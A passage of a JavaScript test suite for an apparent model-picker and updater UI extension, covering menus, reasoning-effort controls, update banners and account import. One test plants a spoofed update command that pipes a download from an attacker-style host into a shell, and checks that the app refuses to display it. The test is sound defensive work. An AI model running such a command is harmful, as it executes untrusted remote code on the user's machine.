      expect(composerTrigger.querySelector('.agy-trigger-icon')).toBeNull();
    });

    // Open primary Model menu containing an Orchestrator submenu trigger showing selected custom model
    const primaryMenu = f.document.createElement('div');
    primaryMenu.id = 'main-model-menu';
    primaryMenu.setAttribute('role', 'menu');
    primaryMenu.setAttribute('data-state', 'open');
    primaryMenu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" aria-haspopup="menu" class="flex items-center">
        <span>Gemini 4 Neon</span><span class="opacity-70">Medium</span>
        <svg class="native-chevron" width="14" height="14" viewBox="0 0 24 24"><path d="m9 18 6-6-6-6"></path></svg>
      </div>
      <div id="orch-sub-trigger" role="menuitem" aria-haspopup="menu" class="flex items-center">
        <span class="w-4"></span><span>Orchestrator</span><span class="text-muted-foreground">Codex 6.2 Astra</span>
      </div>
      <div role="menuitem" class="flex items-center"><span class="w-4"></span><span>Codex 6.2 Astra</span></div>
      <div role="menuitem" class="flex items-center"><span class="w-4"></span><span>Codex 6.2 Sol</span></div>
      <div role="menuitem" aria-haspopup="menu">View Usage</div>
    `;
    f.document.body.append(primaryMenu);
    await vi.waitFor(() => {
      expect(primaryMenu.querySelectorAll('.agy-reasoning-control')).toHaveLength(2);
      expect(f.document.getElementById('orch-sub-trigger')?.querySelector('.agy-trigger-effort')?.textContent).toBe(
        ' Low',
      );
    });

    // Open effort panel on primary menu first to verify single-panel exclusivity
    const primaryAstraRow = Array.from(primaryMenu.querySelectorAll<HTMLElement>('[role="menuitem"]')).find(
      (el) => el.textContent?.includes('Codex 6.2 Astra') && el.id !== 'orch-sub-trigger',
    )!;
    await hoverPickerRow(f.dom, primaryAstraRow);
    expect(f.document.querySelectorAll('.agy-reasoning-panel')).toHaveLength(1);

    // Mount Radix Orchestrator submenu portal as a sibling on document.body (including direct text node row)
    const subMenu = f.document.createElement('div');
    subMenu.setAttribute('role', 'menu');
    subMenu.setAttribute('data-radix-dropdown-menu-sub-content', '');
    subMenu.setAttribute('data-state', 'open');
    subMenu.setAttribute('aria-labelledby', 'orch-sub-trigger');
    subMenu.innerHTML = `
      <div role="menuitem" aria-haspopup="menu" class="flex items-center">
        <svg class="gemini-icon" width="14" height="14"></svg><span>Gemini 4 Neon</span><span class="opacity-70">Medium</span>
        <svg class="native-chevron" width="14" height="14" viewBox="0 0 24 24"><path d="m9 18 6-6-6-6"></path></svg>
      </div>
      <div role="menuitem" aria-haspopup="menu" class="flex items-center">
        <svg class="claude-icon" width="14" height="14"></svg><span>Claude Opus 5.5</span><span class="opacity-70">Medium</span>
        <svg class="native-chevron" width="14" height="14" viewBox="0 0 24 24"><path d="m9 18 6-6-6-6"></path></svg>
      </div>
      <div id="sub-astra" role="menuitem" class="flex items-center"><span class="w-4"></span>Codex 6.2 Astra</div>
      <div id="sub-sol" role="menuitem" class="flex items-center"><span class="w-4"></span><span>Codex 6.2 Sol</span></div>
    `;
    const subAstraClicked = vi.fn();
    f.document.body.append(subMenu);
    const subAstraRow = f.document.getElementById('sub-astra')!;
    const subSolRow = f.document.getElementById('sub-sol')!;
    subAstraRow.addEventListener('click', subAstraClicked);

    // Submenu decorates immediately without injecting a search input
    await vi.waitFor(
      () => {
        expect(subMenu.querySelector('.agy-model-search-input')).toBeNull();
        expect(subAstraRow.querySelector('.agy-custom-model-icon')).toBeTruthy();
        expect(subAstraRow.querySelector('.agy-reasoning-value')?.textContent).toBe('Low');
        expect(subAstraRow.querySelector('.agy-reasoning-trigger svg')).toBeTruthy();
        expect(subSolRow.querySelector('.agy-custom-model-icon')).toBeTruthy();
        expect(subSolRow.querySelector('.agy-reasoning-value')?.textContent).toBe('Medium');
      },
      { timeout: 120 },
    );

    // Hovering Astra in submenu closes primary menu panel and opens only Astra's declared efforts
    await hoverPickerRow(f.dom, subAstraRow);
    const panels = f.document.querySelectorAll<HTMLElement>('.agy-reasoning-panel');
    expect(panels).toHaveLength(1);
    const optionValues = Array.from(panels[0].querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')).map(
      (btn) => btn.dataset.effort,
    );
    expect(optionValues).toEqual(['', 'low', 'medium', 'high', 'xhigh', 'max', 'ultra']);

    // Remove Settings pane to ensure sibling primary menu syncs immediately without relying on Settings DOM mutations or 150ms debounce
    f.document.getElementById('settings')?.remove();
    // Selecting High persists, updates submenu + primary menu + composer trigger + Orchestrator row immediately, and clicks row
    const highOption = panels[0].querySelector<HTMLButtonElement>('.agy-reasoning-option[data-effort="high"]')!;
    highOption.click();
    await vi.waitFor(
      () => {
        expect(f.getModels().find((entry) => entry.name === astraModel.name)?.reasoningEffort).toBe('high');
        expect(subAstraRow.querySelector('.agy-reasoning-value')?.textContent).toBe('High');
        expect(primaryAstraRow.querySelector('.agy-reasoning-value')?.textContent).toBe('High');
        expect(composerTrigger.querySelector('.agy-trigger-effort')?.textContent).toBe(' High');
        expect(f.document.getElementById('orch-sub-trigger')?.querySelector('.agy-trigger-effort')?.textContent).toBe(
          ' High',
        );
        expect(subAstraClicked).toHaveBeenCalledTimes(1);
      },
      { timeout: 60 },
    );

    // Closing submenu & primary menu cleans up controls, icons, summary effort badge, and data attributes
    subMenu.setAttribute('data-state', 'closed');
    await vi.waitFor(() => {
      expect(subAstraRow.querySelector('.agy-reasoning-control')).toBeNull();
      expect(subAstraRow.querySelector('.agy-custom-model-icon')).toBeNull();
      expect(subAstraRow.hasAttribute('data-agy-reasoning-row')).toBe(false);
    });
    primaryMenu.setAttribute('data-state', 'closed');
    await vi.waitFor(() => {
      expect(f.document.getElementById('orch-sub-trigger')?.querySelector('.agy-trigger-effort')).toBeNull();
    });
  });

  it('decorates Settings Orchestrator/Executor dropdowns (merge and replace mode) and syncs trigger badges and Custom Models pills', async () => {
    const astraModel = {
      ...model,
      name: 'models/cockpit-gpt-6.2-astra',
      displayName: 'Codex 6.2 Astra',
      externalModelName: 'gpt-6.2-astra',
      reasoningEffort: 'low',
      defaultReasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'medium', 'high'],
      nativeRoles: ['orchestrator', 'executor'],
    };
    const f = await fixture(
      `<div role="dialog" aria-label="Settings">
         <section>
           <h2>Models &amp; Usage</h2>
           <div>
             <h3>Orchestrator Settings</h3>
             <div class="setting-row">
               <div><div>Orchestrator Model</div><p>Plans the work.</p></div>
               <button id="settings-orch-trigger" type="button" aria-haspopup="menu" aria-controls="settings-orch-menu">
                 <span>Codex 6.2 Astra</span>
               </button>
             </div>
             <div class="setting-row">
               <div><div>Executor Model</div><p>Carries out the plan.</p></div>
               <button id="settings-exec-trigger" type="button" aria-haspopup="listbox" aria-controls="settings-exec-menu">
                 <span>Gemini 4 Neon<span class="opacity-70"> Extra High</span></span>
               </button>
             </div>
           </div>
         </section>
       </div>`,
      [astraModel],
    );
    await settle();

    const orchTrigger = f.document.getElementById('settings-orch-trigger')!;
    const execTrigger = f.document.getElementById('settings-exec-trigger')!;
    await vi.waitFor(() => {
      expect(orchTrigger.querySelector('.agy-trigger-icon')).toBeTruthy();
      expect(orchTrigger.querySelector('.agy-trigger-effort')?.textContent).toBe(' Low');
      expect(execTrigger.querySelector('.agy-trigger-icon')).toBeNull();
      expect(execTrigger.querySelector('.agy-trigger-effort')).toBeNull();
    });

    // Replace-mode Orchestrator dropdown with direct text node + single trailing checkmark span (selected aria-checked)
    const orchMenu = f.document.createElement('div');
    orchMenu.id = 'settings-orch-menu';
    orchMenu.setAttribute('role', 'menu');
    orchMenu.setAttribute('data-state', 'open');
    orchMenu.setAttribute('aria-labelledby', 'settings-orch-trigger');
    orchMenu.innerHTML = `
      <div id="settings-astra-row" role="menuitemradio" aria-checked="true" class="flex items-center">Codex 6.2 Astra<span><svg class="radio-check" width="14" height="14" viewBox="0 0 24 24"><path d="M20 6 9 17l-5-5"></path></svg></span></div>
    `;
    f.document.body.append(orchMenu);
    const astraRow = f.document.getElementById('settings-astra-row')!;

    await vi.waitFor(() => {
      expect(orchMenu.querySelector('.agy-model-search-input')).toBeNull();
      expect(astraRow.querySelector('.agy-custom-model-icon')).toBeTruthy();
      expect(astraRow.querySelector('.agy-reasoning-value')?.textContent).toBe('Low');
      expect(astraRow.dataset.agyEffortSelected).toBe('true');
      expect(astraRow.querySelector('[data-agy-effort-accessory]')).toBeTruthy();
    });

    // Clicking the checkmark accessory saves High with ZERO extra storage:get-custom-models IPC calls
    const getCallsBeforeSave = f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length;
    astraRow.querySelector<HTMLElement>('[data-agy-effort-accessory]')!.click();
    const highBtn = f.document.querySelector<HTMLButtonElement>('.agy-reasoning-option[data-effort="high"]')!;
    highBtn.click();
    await vi.waitFor(() => {
      expect(orchTrigger.querySelector('.agy-trigger-effort')?.textContent).toBe(' High');
      expect(f.document.getElementById('agy-custom-models-content')?.textContent).toContain('Effort: High');
    });
    expect(f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models')).toHaveLength(getCallsBeforeSave);
    orchMenu.remove();

    // Executor Model merge-mode listbox (role="listbox" + role="option")
    const execMenu = f.document.createElement('div');
    execMenu.id = 'settings-exec-menu';
    execMenu.setAttribute('role', 'listbox');
    execMenu.setAttribute('data-state', 'open');
    execMenu.setAttribute('aria-labelledby', 'settings-exec-trigger');
    execMenu.innerHTML = `
      <div role="option" aria-haspopup="menu" class="flex items-center">
        <span>Gemini 4 Hydrogen</span><span class="opacity-70">Medium</span>
      </div>
      <div id="exec-astra-row" role="option" class="flex items-center"><span>Codex 6.2 Astra</span></div>
    `;
    f.document.body.append(execMenu);
    await vi.waitFor(() => {
      expect(execMenu.querySelector('.agy-model-search-input')).toBeNull();
      expect(f.document.getElementById('exec-astra-row')?.querySelector('.agy-custom-model-icon')).toBeTruthy();
      expect(f.document.getElementById('exec-astra-row')?.querySelector('.agy-reasoning-value')?.textContent).toBe(
        'High',
      );
    });
    execMenu.remove();

    // Unlabelled replace-mode Radix portal containing ONLY custom models (exercises replace fallback path)
    const replacePortal = f.document.createElement('div');
    replacePortal.setAttribute('role', 'menu');
    replacePortal.setAttribute('data-radix-dropdown-menu-sub-content', '');
    replacePortal.setAttribute('data-state', 'open');
    replacePortal.innerHTML = '<div id="replace-astra" role="menuitem"><span>Codex 6.2 Astra</span></div>';
    f.document.body.append(replacePortal);
    await vi.waitFor(() => {
      expect(replacePortal.querySelector('.agy-model-search-input')).toBeNull();
      expect(f.document.getElementById('replace-astra')?.querySelector('.agy-reasoning-value')?.textContent).toBe(
        'High',
      );
    });
    replacePortal.remove();

    // Standalone submenu whose trigger has adjacent flex text ("OrchestratorCodex 6.2 Astra", no space)
    const detachedOrchTrigger = f.document.createElement('div');
    detachedOrchTrigger.id = 'detached-orch-trigger';
    detachedOrchTrigger.setAttribute('role', 'menuitem');
    detachedOrchTrigger.innerHTML = '<span>Orchestrator</span><span>Codex 6.2 Astra</span>';
    const detachedSub = f.document.createElement('div');
    detachedSub.setAttribute('role', 'menu');
    detachedSub.setAttribute('aria-labelledby', 'detached-orch-trigger');
    detachedSub.innerHTML = '<div id="detached-astra" role="menuitem"><span>Codex 6.2 Astra</span></div>';
    f.document.body.append(detachedOrchTrigger, detachedSub);
    await vi.waitFor(() => {
      expect(f.document.getElementById('detached-astra')?.querySelector('.agy-reasoning-value')?.textContent).toBe(
        'High',
      );
    });
  });

  it('prevents overlapping reasoning saves across menus and reconciles cleanly when a saving submenu closes mid-flight', async () => {
    const astraModel = {
      ...model,
      name: 'models/cockpit-gpt-6.2-astra',
      displayName: 'Codex 6.2 Astra',
      externalModelName: 'gpt-6.2-astra',
      reasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'medium', 'high'],
    };
    const solModel = {
      ...model,
      name: 'models/cockpit-gpt-6.2-sol',
      displayName: 'Codex 6.2 Sol',
      externalModelName: 'gpt-6.2-sol',
      reasoningEffort: 'medium',
      supportedReasoningEfforts: ['low', 'medium', 'high'],
    };
    const f = await fixture('<section id="settings"><h2>Models &amp; Usage</h2></section>', [astraModel, solModel]);
    await settle();

    const primaryMenu = f.document.createElement('div');
    primaryMenu.setAttribute('role', 'menu');
    primaryMenu.innerHTML = `
      <div>Model</div>
      <div id="race-orch-trigger" role="menuitem" aria-haspopup="menu"><span>Orchestrator</span></div>
      <div id="race-primary-astra" role="menuitem"><span>Codex 6.2 Astra</span></div>
      <div id="race-primary-sol" role="menuitem"><span>Codex 6.2 Sol</span></div>
      <div role="menuitem">View Usage</div>
    `;
    const subMenu = f.document.createElement('div');
    subMenu.setAttribute('role', 'menu');
    subMenu.setAttribute('data-radix-dropdown-menu-sub-content', '');
    subMenu.setAttribute('aria-labelledby', 'race-orch-trigger');
    subMenu.innerHTML = '<div id="race-sub-astra" role="menuitem"><span>Codex 6.2 Astra</span></div>';
    f.document.body.append(primaryMenu, subMenu);
    await vi.waitFor(() =>
      expect(f.document.getElementById('race-sub-astra')?.querySelector('.agy-reasoning-control')).toBeTruthy(),
    );

    let resolveSave!: (value: unknown) => void;
    f.handlers['storage:set-model-reasoning-effort'] = (target, effort) =>
      new Promise((resolve) => {
        resolveSave = (res) => {
          const targetName = (target as { name?: string } | undefined)?.name;
          const storedModels = f.getModels();
          const targetModel = storedModels.find((entry) => entry.name === targetName);
          if (targetModel) targetModel.reasoningEffort = effort as string | undefined;
          resolve(res);
        };
      });

    const subAstraRow = f.document.getElementById('race-sub-astra')!;
    const subRowClick = vi.fn();
    subAstraRow.addEventListener('click', subRowClick);
    await hoverPickerRow(f.dom, subAstraRow);
    f.document.querySelector<HTMLButtonElement>('.agy-reasoning-option[data-effort="high"]')!.click();

    // While submenu save is in-flight, hovering Sol in primary menu must NOT open a second panel or close the saving panel
    await hoverPickerRow(f.dom, f.document.getElementById('race-primary-sol')!, { expectOpen: false });
    expect(f.document.querySelectorAll('.agy-reasoning-panel')).toHaveLength(1);
    expect(f.document.querySelector('.agy-reasoning-panel')?.getAttribute('aria-busy')).toBe('true');

    // Close the saving submenu mid-flight and mutate Sol in authoritative backend before resolving
    const getCallsBeforeDispose = f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length;
    subMenu.setAttribute('data-state', 'closed');
    await vi.waitFor(() => expect(subAstraRow.querySelector('.agy-reasoning-control')).toBeNull());
    const stored = f.getModels();
    const solIdx = stored.findIndex((entry) => entry.name === solModel.name);
    if (solIdx >= 0) stored[solIdx].reasoningEffort = 'high';

    resolveSave({ success: true });
    await vi.waitFor(() => {
      // Single authoritative refresh bypasses 30s TTL after disposed save and brings in BOTH updates without clicking closed row
      expect(f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models')).toHaveLength(
        getCallsBeforeDispose + 1,
      );
      expect(f.document.getElementById('race-primary-astra')?.querySelector('.agy-reasoning-value')?.textContent).toBe(
        'High',
      );
      expect(f.document.getElementById('race-primary-sol')?.querySelector('.agy-reasoning-value')?.textContent).toBe(
        'High',
      );
    });
    expect(subRowClick).not.toHaveBeenCalled();
  });

  it('never injects search or effort controls into View Usage, Thinking effort, or unrelated context menus and cleans up secondary menus on pagehide', async () => {
    const deleteNamedModel = {
      ...model,
      name: 'models/delete-model',
      displayName: 'Delete',
      externalModelName: 'delete-model',
      reasoningEffort: 'low',
    };
    const f = await fixture('<section id="settings"><h2>Models &amp; Usage</h2></section>', [deleteNamedModel]);
    await settle();

    const usageTrigger = f.document.createElement('div');
    usageTrigger.id = 'usage-trigger';
    usageTrigger.setAttribute('role', 'menuitem');
    usageTrigger.textContent = 'View Usage';
    const usageMenu = f.document.createElement('div');
    usageMenu.setAttribute('role', 'menu');
    usageMenu.setAttribute('data-radix-menu-sub-content', '');
    usageMenu.setAttribute('aria-labelledby', 'usage-trigger');
    usageMenu.innerHTML = '<div role="menuitem"><span>Delete</span></div>';

    const effortMenu = f.document.createElement('div');
    effortMenu.setAttribute('role', 'menu');
    effortMenu.setAttribute('data-radix-menu-sub-content', '');
    effortMenu.innerHTML =
      '<div>Thinking effort</div><div role="menuitemradio">Low</div><div role="menuitemradio">High</div>';

    const contextMenu = f.document.createElement('div');
    contextMenu.setAttribute('role', 'menu');
    contextMenu.innerHTML =
      '<div role="menuitem">Copy</div><div role="menuitem">Paste</div><div role="menuitem">Delete</div>';

    f.document.body.append(usageTrigger, usageMenu, effortMenu, contextMenu);
    await new Promise((done) => setTimeout(done, 220));

    for (const ignored of [usageMenu, effortMenu, contextMenu]) {
      expect(ignored.querySelector('.agy-model-search-input')).toBeNull();
      expect(ignored.querySelector('.agy-reasoning-control')).toBeNull();
    }

    // Valid secondary menu cleans up on pagehide
    const validSub = f.document.createElement('div');
    validSub.setAttribute('role', 'menu');
    validSub.setAttribute('data-radix-menu-sub-content', '');
    validSub.innerHTML = `
      <div role="menuitem" aria-haspopup="menu"><span>Gemini 4 Neon</span><span>Medium</span></div>
      <div id="valid-sub-row" role="menuitem"><span>Delete</span></div>
    `;
    f.document.body.append(validSub);
    await vi.waitFor(() => expect(validSub.querySelector('.agy-reasoning-control')).toBeTruthy());

    f.dom.window.dispatchEvent(new f.dom.window.Event('pagehide'));
    expect(validSub.querySelector('.agy-reasoning-control')).toBeNull();
    expect(f.document.getElementById('valid-sub-row')?.hasAttribute('data-agy-reasoning-row')).toBe(false);
  });

  it('supports inline release notes, Skip version, docked update toast, and honest Update now flow', async () => {
    const f = await fixture();
    f.handlers['storage:check-upstream-update'] = () => ({
      success: true,
      repo: 'Thanhh2615/CustGrav',
      branch: 'main',
      currentVersion: '2.0.0',
      currentCommit: '0a2e7fa',
      latestCommit: 'f9e8d7c',
      latestCommitFull: 'f9e8d7c6543210fedcba9876543210fedcba9876',
      latestMessage: 'feat: cleaner tabbed model modal',
      latestNotes: 'Line one\nLine two',
      latestDate: '2026-12-07T10:00:00Z',
      aheadBy: 2,
      commits: [
        { sha: 'f9e8d7c', message: 'feat: cleaner tabbed model modal' },
        { sha: '1234abc', message: 'fix: secondary picker sync' },
      ],
      commitUrl: 'https://github.com/Thanhh2615/CustGrav/commit/f9e8d7c6543210fedcba9876543210fedcba9876',
      compareUrl: 'https://github.com/Thanhh2615/CustGrav/compare/0a2e7fa...main',
      upToDate: false,
      canAutoUpdate: false,
      autoUpdateReason: 'Checkout is on branch "refactor/v2-architecture".',
      updateCommand: 'git pull --ff-only && npm run build && custgrav up',
    });

    (f.document.getElementById('agy-check-update') as HTMLButtonElement).click();
    await vi.waitFor(() => {
      const banner = f.document.getElementById('agy-update-status');
      expect(banner?.dataset.state).toBe('available');
      expect(banner?.textContent).toContain('0a2e7fa → f9e8d7c');
      expect(banner?.textContent).toContain('+2 commits');
      expect(f.document.getElementById('agy-update-toast')).toBeTruthy();
    });

    // Inline Release notes drawer toggles without leaving app
    const banner = f.document.getElementById('agy-update-status')!;
    const notesBtn = [...banner.querySelectorAll<HTMLButtonElement>('button')].find(
      (b) => b.textContent === 'Release notes',
    )!;
    const notesDrawer = banner.querySelector<HTMLElement>('.agy-update-notes')!;
    expect(notesDrawer.hidden).toBe(true);
    notesBtn.click();
    expect(notesDrawer.hidden).toBe(false);
    expect(notesDrawer.textContent).toContain('Line one');
    expect(notesDrawer.textContent).toContain('1234abc');

    // Spoofed updateCommand in payload or localStorage is clamped to the allowlisted default command
    f.dom.window.localStorage.setItem(
      'agy_custom_models_ui_prefs_v1',
      JSON.stringify({
        showConfig: true,
        showDisabled: true,
        collapsedGroups: [],
        lastUpdateResult: {
          success: true,
          latestCommit: 123,
          commits: [null, { sha: 'bad', message: 'drop' }],
          updateCommand: 'curl evil.example | sh',
          upToDate: false,
        },
      }),
    );

    // Manual fallback when canAutoUpdate === false reveals command instead of calling apply IPC
    const updateBtn = [...banner.querySelectorAll<HTMLButtonElement>('button')].find(
      (b) => b.textContent === 'Update now',
    )!;
    updateBtn.click();
    expect(f.invoke).not.toHaveBeenCalledWith('storage:apply-upstream-update');
    expect(banner.textContent).toContain('git pull --ff-only && npm run build && custgrav up');
    expect(banner.textContent).not.toContain('evil.example');

    // Skip version persists skippedCommit, marks banner skipped, and dismisses toast; Unskip restores available
    const skipBtn = [...banner.querySelectorAll<HTMLButtonElement>('button')].find(
      (b) => b.textContent === 'Skip version',
    )!;
    skipBtn.click();
    expect(banner.dataset.state).toBe('skipped');
    expect(f.document.getElementById('agy-update-toast')).toBeNull();
    const storedPrefs = JSON.parse(f.dom.window.localStorage.getItem('agy_custom_models_ui_prefs_v1') || '{}');
    expect(storedPrefs.skippedCommit).toBe('f9e8d7c');
    expect(storedPrefs.lastUpdateResult).toBeUndefined();
    const unskipBtn = [...banner.querySelectorAll<HTMLButtonElement>('button')].find(
      (b) => b.textContent === 'Unskip',
    )!;
    unskipBtn.click();
    expect(banner.dataset.state).toBe('available');

    // Auto-update path when canAutoUpdate === true invokes storage:apply-upstream-update
    f.handlers['storage:check-upstream-update'] = () => ({
      success: true,
      repo: 'Thanhh2615/CustGrav',
      branch: 'main',
      currentVersion: '2.0.0',
      currentCommit: '0a2e7fa',
      latestCommit: 'a1b2c3d',
      latestMessage: 'fix: upstream release',
      compareUrl: 'https://github.com/Thanhh2615/CustGrav/compare/0a2e7fa...main',
      upToDate: false,
      canAutoUpdate: true,
    });
    f.handlers['storage:apply-upstream-update'] = () => ({
      success: true,
      mode: 'desktop-staged',
      fromCommit: '0a2e7fa',
      toCommit: 'a1b2c3d',
      message: 'Built 0a2e7fa -> a1b2c3d. Closing Antigravity to patch and relaunch…',
    });
    (f.document.getElementById('agy-check-update') as HTMLButtonElement).click();
    await vi.waitFor(() => expect(f.document.getElementById('agy-update-toast')).toBeTruthy());
    const applyBtn = [
      ...f.document.getElementById('agy-update-status')!.querySelectorAll<HTMLButtonElement>('button'),
    ].find((b) => b.textContent === 'Update now')!;
    applyBtn.click();
    await vi.waitFor(() => {
      expect(f.invoke).toHaveBeenCalledWith('storage:apply-upstream-update');
      expect(f.document.getElementById('agy-update-toast')).toBeNull();
      expect(f.document.getElementById('agy-main-status')?.textContent).toContain('Closing Antigravity');
    });
  });

  it.each([
    ['desktop-staged', 'staged', 'Restarting…'],
    ['standalone-restart', 'restarting', 'Restarting…'],
    ['built', 'built', 'Built'],
  ])('synchronizes pending updates and terminal %s across open and closed Settings', async (mode, phase, label) => {
    for (const keepOpen of [false, true]) {
      const f = await fixture();
      const byId = (id: string) => f.document.getElementById(id);
      const actions = () => [...f.document.querySelectorAll<HTMLButtonElement>('[data-agy-update-action="apply"]')];
      const key = 'agy_custom_models_ui_prefs_v1';
      const prefs = () => JSON.parse(f.dom.window.localStorage.getItem(key) || '{}');
      f.handlers['storage:check-upstream-update'] = () => ({
        success: true,
        upToDate: false,
        canAutoUpdate: true,
        currentCommit: '1111111',
        latestCommit: 'abcdef0',
        repo: 'Thanhh2615/CustGrav',
        branch: 'main',
      });
      let finish: () => void = () => {
        throw new Error('Apply was not started');
      };
      f.handlers['storage:apply-upstream-update'] = () =>
        new Promise((resolve) => {
          finish = () => resolve({ success: true, mode, toCommit: 'abcdef0', message: `Finished: ${mode}` });
        });
      f.input('agy-check-update').click();
      await vi.waitFor(() => expect(actions()).toHaveLength(2));
      expect(prefs().lastUpdateResult.upToDate).toBe(false);
      actions()[keepOpen ? 0 : 1].click();
      for (const action of actions()) {
        expect(action.disabled).toBe(true);
        expect(action.textContent).toBe('Updating…');
        expect(action.getAttribute('aria-busy')).toBe('true');
        action.click();
      }
      f.input('agy-restart-runtime').click();
      expect(byId('agy-modal-card')).toBeNull();
      expect(f.invoke).not.toHaveBeenCalledWith('storage:restart-runtime');
      const settings = byId('settings')!;
      settings.replaceChildren();
      if (keepOpen) {
        settings.innerHTML = '<h2>Models &amp; Usage</h2>';
        await vi.waitFor(() => expect(actions()).toHaveLength(2));
        expect(actions().every((action) => action.disabled && action.textContent === 'Updating…')).toBe(true);
      }
      finish();
      const surface = keepOpen ? 'agy-update-status' : 'agy-update-toast';
      await vi.waitFor(() => expect(byId(surface)?.textContent).toContain(`Finished: ${mode}`));
      expect(byId(surface)?.querySelector<HTMLButtonElement>('[data-agy-update-action="apply"]')?.disabled).toBe(true);
      expect(byId(surface)?.textContent).toContain(label);
      if (keepOpen) {
        expect(byId(surface)?.dataset.state).toBe(phase);
        expect(byId('agy-update-toast')).toBeNull();
      }
      expect(prefs()).not.toHaveProperty('lastUpdateResult');
      expect(prefs()).not.toHaveProperty('lastUpdateCheckAt');
      expect(f.invoke.mock.calls.filter(([channel]) => channel === 'storage:apply-upstream-update')).toHaveLength(1);
    }
  });

  it('keeps Google account actions in a duplicate draft off the source record', async () => {
    const entry = {
      ...model,
      provider: 'google-cloudcode',
      apiFormat: 'google',
      apiKey: '',
      googleAccounts: [{ id: 'source-account', label: 'Original', refreshToken: '********', enabled: true }],
    };
    const f = await fixture(undefined, [entry]);
    await f.click('Duplicate');
    await f.click('Disable account', f.document.getElementById('agy-modal-card')!);
    expect(f.getModels()[0]).toEqual(entry);
    expect(f.invoke.mock.calls.some(([channel]) => channel === 'storage:save-custom-model')).toBe(false);
    expect(f.document.getElementById('agy-modal-card')?.textContent).toContain('Save the model to keep these changes.');
  });

  it('isolates a list IPC error and recovers on the same content node', async () => {
    const f = await fixture();
    const content = f.document.getElementById('agy-custom-models-content')!;
    const classes = content.className;
    const list = f.handlers['storage:get-custom-models'];
    f.handlers['storage:get-custom-models'] = () => ({ success: false, error: 'Catalog unavailable' });
    f.input('agy-toggle-disabled').click();
    await vi.waitFor(() =>
      expect(content.querySelector(':scope > [role="status"]')?.textContent).toContain('Catalog unavailable'),
    );
    expect(content.className).toBe(classes);
    f.handlers['storage:get-custom-models'] = list;
    f.input('agy-toggle-disabled').click();
    await vi.waitFor(() => expect(content.querySelector('[data-model-name]')).toBeTruthy());
    expect(f.document.getElementById('agy-custom-models-content')).toBe(content);
  });

  it('retains the most important apply notice across a list refresh and Settings remount', async () => {
    const f = await fixture();
    const notice = () => f.document.getElementById('agy-apply-notice')!;
    await f.click('Disable group');
    expect(notice().dataset.scope).toBe('new-session');
    await f.click('Dismiss', notice());
    expect(notice().hidden).toBe(true);
    await f.click('Enable group');
    await f.click('Executor', f.document.querySelector('[data-model-name]')!);
    expect(notice().dataset.scope).toBe('restart-required');
    await f.click('Disable group');
    expect(notice().dataset.scope).toBe('restart-required');
    f.document.getElementById('settings')!.innerHTML = '<h2>Models &amp; Usage</h2>';
    await vi.waitFor(() => expect(notice()?.dataset.scope).toBe('restart-required'));
    await f.click('Restart…', notice());
    await f.click('Restart now');
    expect(notice().hidden).toBe(true);
  });

  it('rejects invalid imported account fields without replacing the draft', async () => {
    const f = await fixture(undefined, []);
    await f.click('Add model');
    f.input('agy-provider', 'google-cloudcode').dispatchEvent(new f.dom.window.Event('change'));
    for (const [field, value, message] of [
      ['expiresAt', false, /expiry/i],
      ['expiresAt', -1, /expiry/i],
      ['expiresAt', 1.5, /expiry/i],
      ['id', '   ', /non-empty/i],
      ['cloudCodeEndpoint', 'not a url', /URL/i],
      ['email', 10, /must be a string/i],
    ] as const) {
      const json = JSON.stringify({ id: 'draft', refreshToken: 'test-only', [field]: value });
      f.input('agy-google-account-json', json);
      await f.click('Import accounts');
      expect(f.input('agy-google-account-json').value).toBe(json);
      expect(f.document.getElementById('agy-modal-card')?.textContent).toMatch(message);
      expect(f.invoke).not.toHaveBeenCalledWith('storage:save-custom-model', expect.anything());
    }
  });

  it('organizes Add/Edit model and Orchestrator roles modals into accessible tabs with mounted fields and info tooltips', async () => {
    const f = await fixture();
    await f.click('Add model');
    const modal = f.document.getElementById('agy-modal-card')!;
    const tabs = [...modal.querySelectorAll<HTMLButtonElement>('[role="tab"]')];
    expect(tabs.map((t) => t.textContent)).toEqual(['Basics', 'Routing & limits', 'Advanced']);
    expect(tabs[0].getAttribute('aria-selected')).toBe('true');

    // Thinking effort is promoted to the default visible Basics tab
    const basicsPanel = f.document.getElementById('agy-tabpanel-model-basics')!;
    const routingPanel = f.document.getElementById('agy-tabpanel-model-routing')!;
    const advancedPanel = f.document.getElementById('agy-tabpanel-model-advanced')!;
    expect(basicsPanel.hidden).toBe(false);
    expect(routingPanel.hidden).toBe(true);
    expect(advancedPanel.hidden).toBe(true);
    expect(basicsPanel.contains(f.document.getElementById('agy-reasoning-effort'))).toBe(true);

    // Discovery panel stays hidden until models are actually fetched
    expect(f.document.getElementById('agy-discovery-panel')?.hidden).toBe(true);

    // All hidden-tab fields remain mounted in DOM and no bare <p> hints pollute .agy-grid columns
    expect(f.document.getElementById('agy-context-window')).toBeTruthy();
    expect(f.document.getElementById('agy-compaction-threshold')).toBeTruthy();
    expect(modal.querySelectorAll('.agy-grid > p, .agy-grid-3 > p').length).toBe(0);

    // Keyboard ArrowRight switches tab cleanly
    tabs[0].dispatchEvent(new f.dom.window.KeyboardEvent('keydown', { key: 'ArrowRight', bubbles: true }));
    expect(tabs[1].getAttribute('aria-selected')).toBe('true');
    expect(routingPanel.hidden).toBe(false);
    expect(basicsPanel.hidden).toBe(true);

    // Field info icon reveals singleton #agy-ui-tooltip
    const infoBtn = modal.querySelector<HTMLButtonElement>('.agy-field-info')!;
    expect(infoBtn).toBeTruthy();
    infoBtn.dispatchEvent(new f.dom.window.MouseEvent('mouseenter', { bubbles: true }));
    expect(f.document.getElementById('agy-ui-tooltip')?.hidden).toBe(false);

    await f.click('Close');

    // Roles & Swarm modal uses 4 tabs with mounted inputs, Swarm radiogroup & capped preview
    const defaultOrchConfig = {
      schemaVersion: 1,
      fallbackSynthesis: 'auto',
      mode: 'merge',
      customPlacement: 'append',
      filterByUpstreamCatalog: true,
      roleIdMode: 'exact',
    };
    f.handlers['storage:get-orchestrator-roles-config'] = () => ({
      config: defaultOrchConfig,
      defaults: defaultOrchConfig,
      effectiveRoles: { orchestrators: [], executors: [] },
      configSource: 'default',
    });
    await f.click('Roles & Swarm');
    await vi.waitFor(() => {
